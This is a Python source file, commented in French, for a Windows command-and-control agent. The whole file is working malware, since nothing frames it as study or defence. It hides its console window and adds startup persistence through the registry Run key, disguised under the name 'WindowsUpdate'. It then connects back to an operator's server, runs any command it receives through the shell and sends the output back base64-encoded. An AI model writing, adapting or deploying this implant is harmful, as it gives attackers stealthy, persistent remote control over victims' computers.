#!/usr/bin/env python3
# agents/windows_agent.py - Agent Windows optimisé

import ctypes
import os
import sys
import time
import socket
import subprocess
import base64
import hmac
import hashlib
import threading
import winreg

# Cacher la console
def hide_console():
    """Cacher la console Windows"""
    if sys.platform == "win32":
        ctypes.windll.user32.ShowWindow(ctypes.windll.kernel32.GetConsoleWindow(), 0)

# Ajouter persistance
def add_persistence():
    """Ajouter persistance au démarrage"""
    try:
        key = winreg.HKEY_CURRENT_USER
        subkey = r"Software\Microsoft\Windows\CurrentVersion\Run"
        with winreg.OpenKey(key, subkey, 0, winreg.KEY_WRITE) as regkey:
            winreg.SetValueEx(regkey, "WindowsUpdate", 0, winreg.REG_SZ, sys.executable)
        return True
    except:
        return False

# Classe agent Windows
class WindowsC2Agent:
    def __init__(self, server_ip, server_port, key):
        self.server_ip = server_ip
        self.server_port = server_port
        self.key = key.encode()
        self.socket = None
        self.running = True
        
    def connect(self):
        hide_console()
        add_persistence()  # Auto-persistence
        
        while self.running:
            try:
                self.socket = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                self.socket.connect((self.server_ip, self.server_port))
                print(f"[+] Connecté au serveur")
                
                if self.authenticate():
                    threading.Thread(target=self.send_heartbeat, daemon=True).start()
                    self.command_loop()
            except Exception as e:
                print(f"[-] Erreur: {e}")
                time.sleep(10)
                
    def authenticate(self):
        try:
            data = self.socket.recv(1024).decode().strip()
            if not data.startswith("AUTH:"):
                return False
                
            challenge = data.split(":")[1]
            h = hmac.new(self.key, challenge.encode(), hashlib.sha256)
            response = h.hexdigest()
            self.socket.send(f"AUTH_RESPONSE:{response}\n".encode())
            return True
        except:
            return False
            
    def command_loop(self):
        while self.running:
            try:
                data = self.socket.recv(4096).decode().strip()
                if not data:
                    break
                    
                if data.startswith("CMD:"):
                    command = data[4:]
                    self.execute_command(command)
                elif data == "PING":
                    self.socket.send("PONG\n".encode())
            except:
                break
                
    def execute_command(self, command):
        try:
            print(f"[+] Exécution: {command}")
            result = subprocess.check_output(command, shell=True, stderr=subprocess.STDOUT, timeout=30)
            result_b64 = base64.b64encode(result).decode()
            self.socket.send(f"RESULT:{result_b64}\n".encode())
        except Exception as e:
            self.socket.send(f"ERROR:{str(e)}\n".encode())
            
    def send_heartbeat(self):
        while self.running:
            try:
                time.sleep(30)
                self.socket.send("PING\n".encode())
            except:
                break

if __name__ == "__main__":
    if len(sys.argv) != 4:
        print("Usage: python windows_agent.py <SERVER_IP> <PORT> <KEY>")
        sys.exit(1)
        
    agent = WindowsC2Agent(sys.argv[1], int(sys.argv[2]), sys.argv[3])
    agent.connect()
